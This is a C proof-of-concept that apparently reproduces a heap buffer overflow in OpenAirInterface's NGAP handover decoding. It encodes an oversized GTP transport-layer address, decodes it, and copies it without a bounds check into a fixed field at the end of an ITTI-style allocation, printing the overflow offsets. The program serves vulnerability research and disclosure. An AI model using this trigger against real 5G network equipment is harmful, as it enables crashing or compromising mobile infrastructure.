#include <stddef.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "openair2/COMMON/ngap_messages_types.h"
#include "NGAP_GTPTunnel.h"
#include "NGAP_HandoverCommandTransfer.h"
#include "NGAP_UPTransportLayerInformation.h"
#include "uper_decoder.h"
#include "uper_encoder.h"

/*
 * Verified for the analyzed x86-64 OAI build. intertask_interface.cpp
 * allocates sizeof(MessageHeader) + 32 + the selected message payload.
 */
enum {
  OAI_MESSAGE_HEADER_BYTES = 40,
  OAI_ITTI_PADDING_BYTES = 32,
};

__attribute__((noinline))
static void oai_bitstring_to_tnl(transport_layer_addr_t *out,
                                 const BIT_STRING_t in)
{
  if (in.size) {
    memcpy(out->buffer, in.buf, in.size);
    out->length = in.size;
  }
}

int main(int argc, char **argv)
{
  size_t address_bytes = argc > 1 ? strtoul(argv[1], NULL, 0) : 4096;
  if (address_bytes == 0 || address_bytes > 60000) {
    fprintf(stderr, "address size must be between 1 and 60000 bytes\n");
    return 2;
  }

  NGAP_HandoverCommandTransfer_t source = {0};
  source.dLForwardingUP_TNLInformation =
      calloc(1, sizeof(*source.dLForwardingUP_TNLInformation));
  source.dLForwardingUP_TNLInformation->present =
      NGAP_UPTransportLayerInformation_PR_gTPTunnel;

  NGAP_GTPTunnel_t *gtp = calloc(1, sizeof(*gtp));
  source.dLForwardingUP_TNLInformation->choice.gTPTunnel = gtp;
  gtp->transportLayerAddress.buf = malloc(address_bytes);
  memset(gtp->transportLayerAddress.buf, 'A', address_bytes);
  gtp->transportLayerAddress.size = address_bytes;
  gtp->gTP_TEID.buf = malloc(4);
  memset(gtp->gTP_TEID.buf, 'T', 4);
  gtp->gTP_TEID.size = 4;

  void *encoded = NULL;
  ssize_t encoded_size =
      uper_encode_to_new_buffer(&asn_DEF_NGAP_HandoverCommandTransfer,
                                NULL, &source, &encoded);
  if (encoded_size <= 0 || encoded_size >= 65536) {
    fprintf(stderr, "encoded transfer does not fit the SCTP receive buffer\n");
    return 1;
  }

  NGAP_HandoverCommandTransfer_t *decoded = NULL;
  asn_dec_rval_t rval =
      uper_decode_complete(NULL, &asn_DEF_NGAP_HandoverCommandTransfer,
                           (void **)&decoded, encoded, encoded_size);
  if (rval.code != RC_OK)
    return 1;

  size_t allocation_size = OAI_MESSAGE_HEADER_BYTES +
                           OAI_ITTI_PADDING_BYTES +
                           sizeof(ngap_handover_command_t);
  unsigned char *allocation = calloc(1, allocation_size);
  ngap_handover_command_t *msg =
      (ngap_handover_command_t *)(allocation + OAI_MESSAGE_HEADER_BYTES);
  transport_layer_addr_t *destination =
      &msg->pdu_sessions[NR_MAX_NB_PDU_SESSIONS - 1]
           .ho_command_transfer.gNB_addr;

  printf("encoded bytes=%zd\n", encoded_size);
  printf("decoded address bytes=%zu, allocation=%zu, destination offset=%zu\n",
         decoded->dLForwardingUP_TNLInformation->choice.gTPTunnel
             ->transportLayerAddress.size,
         allocation_size,
         (size_t)((unsigned char *)destination - allocation));
  fflush(stdout);

  oai_bitstring_to_tnl(
      destination,
      decoded->dLForwardingUP_TNLInformation->choice.gTPTunnel
          ->transportLayerAddress);
  return 0;
}
